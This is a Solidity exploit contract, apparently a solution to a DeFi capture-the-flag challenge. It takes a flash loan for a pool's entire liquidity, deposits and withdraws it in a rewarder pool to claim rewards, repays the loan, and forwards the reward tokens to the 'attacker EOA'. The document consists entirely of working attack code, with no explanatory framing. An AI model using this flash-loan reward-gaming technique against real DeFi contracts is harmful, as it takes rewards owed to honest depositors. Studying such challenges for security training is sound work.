function attack() public {
    // take a flash loan, deposit into rewards pool
    // receive rewards, pay back flash loan

    uint256 flashLoanBalance =
        liquidityToken.balanceOf(address(flashLoanPool));
    // approve amount of flashloan for rewarderPool.deposit
    liquidityToken.approve(address(rewarderPool), flashLoanBalance);
    flashLoanPool.flashLoan(flashLoanBalance);

    // send reward tokens to attacker EOA
    require(rewardToken.balanceOf(address(this)) > 0, "reward balance was 0");
    bool success =
        rewardToken.transfer(
            msg.sender,
            rewardToken.balanceOf(address(this))
        );
    require(success, "reward transfer failed");
}

// called by IFlashLoanerPool::flashLoan
function receiveFlashLoan(uint256 amount) external {
    // deposit distributes rewards already
    rewarderPool.deposit(amount);
    rewarderPool.withdraw(amount);
    // pay back to flash loan sender
    liquidityToken.transfer(address(flashLoanPool), amount);
}